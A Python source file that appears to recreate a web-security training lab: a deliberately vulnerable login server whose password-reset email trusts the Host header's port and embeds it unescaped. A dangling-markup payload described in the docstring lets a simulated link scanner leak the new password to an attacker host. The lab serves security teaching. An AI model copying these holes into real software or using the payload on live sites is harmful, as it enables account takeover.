#!/usr/bin/env python3
"""Vulnerable server for the 'Password reset poisoning via dangling markup' lab
(PRACTITIONER, PortSwigger Web Security Academy).

The chain:

1. `POST /forgot-password` builds the reset link from the raw `Host` header.
   The *hostname* is validated, but the *port* is copied verbatim -- so an
   attacker can push `:'<a href="//attacker/?` into the URL.
2. The email template interpolates that URL into a **single-quoted** `href`
   attribute without HTML-escaping it. The injected `'` closes the attribute
   and `<a href="//attacker/?` opens a new anchor whose `"` never closes
   (dangling markup), so the rest of the mail -- the new password included --
   becomes part of the attacker's URL.
3. The outbound mail scanner ("MacCarthy Email Security service") fetches
   every link in the mail, so it walks straight into the attacker's server
   carrying the password in the query string.

Password resets are mailed to the exploit server's inbox (`/email`), where the
raw view is unsanitised.
"""
import hashlib
import html
import os
import re
import secrets
import sys
import threading
import time
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

PORT = int(os.environ.get('PORT', '6920'))
# Where reset mail is delivered (the exploit server's inbox).
MAIL_URL = os.environ.get('MAIL_URL', 'http://127.0.0.1:6922/email/receive')
# Domain shown in the "To:" header of the mail.
MAIL_DOMAIN = os.environ.get('MAIL_DOMAIN', '127.0.0.1:6922')
# Hostnames the application accepts. Only the hostname is checked -- the port
# is taken on trust, which is the whole vulnerability.
ALLOWED_HOSTNAMES = {'127.0.0.1', 'localhost', 'academy.lvh.me', 'lab'}
for _extra in os.environ.get('EXTRA_HOSTNAMES', '').split(','):
    if _extra.strip():
        ALLOWED_HOSTNAMES.add(_extra.strip().lower())

USERS = {
    'wiener': {'password': 'peter', 'email': 'wiener@' + MAIL_DOMAIN},
    'carlos': {'password': None, 'email': 'carlos@' + MAIL_DOMAIN},
}
SESSIONS = {}
LOCK = threading.Lock()
SCANNER_DELAY = float(os.environ.get('SCANNER_DELAY', '0.25'))

RESET_TEMPLATE = (
    "<p>Hello!</p>"
    "<p>Please <a href='{link}/login'>click here</a> to login with your "
    "new password: {password}</p>"
    "<p>Thanks,<br/>Support team</p>"
    "<i>This email has been scanned by the MacCarthy Email Security service</i>"
)


def log(msg):
    sys.stderr.write('[lab] %s\n' % msg)
    sys.stderr.flush()


# --------------------------------------------------------------------------
# Host header handling -- the vulnerable part
# --------------------------------------------------------------------------

def split_host(host):
    """Split `host[:port]` into (hostname, port). The port can be anything."""
    if not host:
        return '', ''
    if host.startswith('['):                                  # IPv6 literal
        end = host.find(']')
        if end == -1:
            return host, ''
        rest = host[end + 1:]
        return host[:end + 1], rest[1:] if rest.startswith(':') else ''
    if ':' in host:
        hostname, _, port = host.partition(':')
        return hostname, port
    return host, ''


def host_is_allowed(host):
    """VULN: validates the hostname but accepts *any* string as the port."""
    hostname, _port = split_host(host)
    return hostname.lower() in ALLOWED_HOSTNAMES


def base_url(host):
    """VULN: the port is pasted into the URL with no validation and no escaping."""
    hostname, port = split_host(host)
    scheme = os.environ.get('LAB_SCHEME', 'http')
    if port:
        return '%s://%s:%s' % (scheme, hostname, port)
    return '%s://%s' % (scheme, hostname)


# --------------------------------------------------------------------------
# Mail
# --------------------------------------------------------------------------

def new_password():
    return secrets.token_urlsafe(9)[:10]


def deliver(to, sender, subject, body):
    data = urllib.parse.urlencode({'to': to, 'from': sender,
                                   'subject': subject, 'body': body,
                                   'sent': time.strftime('%Y-%m-%d %H:%M:%S +0000',
                                                         time.gmtime())}).encode()
    req = urllib.request.Request(MAIL_URL, data=data)
    try:
        urllib.request.urlopen(req, timeout=8).read()
        log('mail delivered to %s' % to)
    except Exception as exc:                                  # noqa: BLE001
        log('mail delivery failed: %s' % exc)


def send_reset_email(user, host):
    password = new_password()
    link = base_url(host)
    # VULN: `link` goes straight into a single-quoted attribute, unescaped.
    body = RESET_TEMPLATE.format(link=link, password=password)
    with LOCK:
        USERS[user]['password'] = password
    log('reset for %s: link=%r password=%s' % (user, link, password))
    deliver(USERS[user]['email'], 'no-reply@' + MAIL_DOMAIN,
            'Account recovery', body)
    threading.Thread(target=scan_mail, args=(body,), daemon=True).start()
    return password


# --------------------------------------------------------------------------
# The mail scanner -- this is what actually exfiltrates the password
# --------------------------------------------------------------------------

HREF_DOUBLE = re.compile(r'href="([^"]*)', re.I)
HREF_SINGLE = re.compile(r"href='([^']*)'", re.I)


def extract_urls(body):
    """Collect links the way a mail scanner does.

    Note `HREF_DOUBLE` has no required closing quote: for dangling markup the
    attribute never terminates, so the match runs to the end of the document.
    """
    urls = []
    for rx in (HREF_DOUBLE, HREF_SINGLE):
        for m in rx.finditer(body):
            raw = html.unescape(m.group(1)).strip()
            if raw.startswith('//'):
                raw = 'http:' + raw
            if raw.startswith(('http://', 'https://')):
                urls.append(raw)
    return urls


def raw_get(url):
    """Fetch a URL the way a simplistic mail scanner does.

    Dangling markup produces a URL containing quotes, angle brackets, spaces
    and the victim's password. A real scanner keeps all of that and only
    percent/plus-encodes the bytes that would break its request line -- which
    is exactly how the password ends up in the attacker's access log.
    """
    p = urlparse(url)
    host = p.netloc
    if not host or ':' not in host:
        host = host + ':80'
    target = p.path or '/'
    if p.query:
        target += '?' + p.query
    if not target.startswith('/'):
        target = '/' + target
    # Replace only what HTTP forbids in a request target.
    target = target.replace(' ', '+').replace('\r', '').replace('\n', '')
    request = ('GET %s HTTP/1.1\r\nHost: %s\r\n'
               'User-Agent: MacCarthy-Scanner/1.0\r\nConnection: close\r\n\r\n'
               % (target, host))
    hostname, _, port = host.partition(':')
    import socket
    sock = socket.create_connection((hostname, int(port or 80)), timeout=6)
    try:
        sock.sendall(request.encode('utf-8', 'replace'))
        chunks = []
        while True:
            b = sock.recv(4096)
            if not b:
                break
            chunks.append(b)
            if sum(len(c) for c in chunks) > 16384:
                break
        return b''.join(chunks)
    finally:
        sock.close()


def scan_mail(body):
    time.sleep(SCANNER_DELAY)
    for url in extract_urls(body):
        log('scanner: GET %s' % url[:200])
        try:
            raw_get(url)
        except Exception as exc:                              # noqa: BLE001
            log('scanner: %s' % exc)


# --------------------------------------------------------------------------
# HTML
# --------------------------------------------------------------------------

STYLE = """<style>
body{font-family:system-ui,sans-serif;margin:2rem;max-width:56rem}
table{border-collapse:collapse}td,th{border:1px solid #ccc;padding:.4rem;vertical-align:top}
pre{background:#f4f4f4;padding:.6rem;white-space:pre-wrap;word-break:break-all}
.dirty-body{border:1px dashed #bbb;padding:.4rem}
</style>"""


def page(title, inner):
    return ('<!DOCTYPE html><html><head><meta charset="utf-8">'
            '<title>%s</title>%s</head><body><h1>%s</h1>%s</body></html>'
            % (html.escape(title), STYLE, html.escape(title), inner))


def csrf_for(sid):
    return hashlib.md5(('csrf' + sid).encode()).hexdigest()


LOGIN_FORM = """<form method="POST" action="/login">
<input name="username" placeholder="Username" autocomplete="off">
<input name="password" type="password" placeholder="Password">
<input type="hidden" name="csrf" value="%s">
<input type="submit" value="Log in"></form>
<p><a href="/forgot-password">Forgot password?</a></p>"""

FORGOT_FORM = """<form method="POST" action="/forgot-password">
<input name="username" placeholder="Username" autocomplete="off">
<input type="hidden" name="csrf" value="%s">
<input type="submit" value="Send reset email"></form>"""


class Handler(BaseHTTPRequestHandler):
    server_version = 'Academy'
    protocol_version = 'HTTP/1.1'

    def log_message(self, fmt, *args):
        log('%s %s' % (self.address_string(), fmt % args))

    # -- helpers ---------------------------------------------------------
    def _send(self, code, body, headers=None, ctype='text/html; charset=utf-8'):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header('Content-Type', ctype)
        self.send_header('Content-Length', str(len(body)))
        for k, v in (headers or []):
            self.send_header(k, v)
        self.end_headers()
        if self.command != 'HEAD':
            self.wfile.write(body)

    def _sid(self):
        m = re.search(r'session=([^;]+)', self.headers.get('Cookie', ''))
        return m.group(1) if m else None

    def _authed(self):
        sid = self._sid()
        if not sid:
            return None
        with LOCK:
            return SESSIONS.get(sid)

    def _form(self):
        try:
            length = int(self.headers.get('Content-Length', '0') or 0)
        except ValueError:
            length = 0
        raw = self.rfile.read(length) if length else b''
        return parse_qs(raw.decode('utf-8', 'replace'))

    # -- routes ----------------------------------------------------------
    def do_GET(self):
        path = urlparse(self.path).path
        sid = self._sid() or secrets.token_hex(16)
        cookie = [('Set-Cookie', 'session=%s; Path=/; HttpOnly' % sid)]

        if path in ('/', '/login'):
            self._send(200, page('Login', LOGIN_FORM % csrf_for(sid)), cookie)
        elif path == '/forgot-password':
            self._send(200, page('Forgot password',
                                 FORGOT_FORM % csrf_for(sid)), cookie)
        elif path == '/my-account':
            user = self._authed()
            if not user:
                self._send(302, '', [('Location', '/login')])
                return
            self._send(200, page('My account',
                                 '<p>Your username is: %s</p>'
                                 '<p>Your email is: %s</p>'
                                 '<p><a href="/logout">Log out</a></p>'
                                 % (html.escape(user),
                                    html.escape(USERS[user]['email']))))
        elif path == '/logout':
            sid = self._sid()
            if sid:
                with LOCK:
                    SESSIONS.pop(sid, None)
            self._send(302, '', [('Location', '/login'),
                                 ('Set-Cookie',
                                  'session=; Path=/; Max-Age=0')])
        else:
            self._send(404, page('Not Found', '<p>404</p>'))

    def do_POST(self):
        path = urlparse(self.path).path
        form = self._form()
        sid = self._sid() or secrets.token_hex(16)

        if path == '/login':
            username = form.get('username', [''])[0]
            password = form.get('password', [''])[0]
            info = USERS.get(username)
            if info and info['password'] and info['password'] == password:
                new_sid = secrets.token_hex(16)
                with LOCK:
                    SESSIONS[new_sid] = username
                self._send(302, '', [('Location',
                                      '/my-account?id=%s' % username),
                                     ('Set-Cookie',
                                      'session=%s; Path=/; HttpOnly' % new_sid)])
            else:
                self._send(200, page('Login', LOGIN_FORM % csrf_for(sid) +
                                     '<p style="color:#b00">'
                                     'Invalid username or password</p>'))
        elif path == '/forgot-password':
            if form.get('csrf', [''])[0] != csrf_for(sid):
                self._send(400, page('Error', '<p>Invalid CSRF token</p>'))
                return
            username = form.get('username', [''])[0]
            if username not in USERS:
                self._send(200, page('Forgot password',
                                     FORGOT_FORM % csrf_for(sid) +
                                     '<p style="color:#b00">Unknown user</p>'))
                return
            host = self.headers.get('Host', '')
            # VULN: hostname is checked, the port is not.
            if not host_is_allowed(host):
                self._send(400, page('Error', '<p>Invalid Host header</p>'))
                return
            send_reset_email(username, host)
            self._send(200, page('Forgot password',
                                 FORGOT_FORM % csrf_for(sid) +
                                 '<p>An email has been sent to your address.</p>'))
        else:
            self._send(404, page('Not Found', '<p>404</p>'))


def main():
    srv = ThreadingHTTPServer(('0.0.0.0', PORT), Handler)
    log('listening on :%d  allowed hostnames=%s  mail=%s'
        % (PORT, ','.join(sorted(ALLOWED_HOSTNAMES)), MAIL_URL))
    srv.serve_forever()


if __name__ == '__main__':
    main()
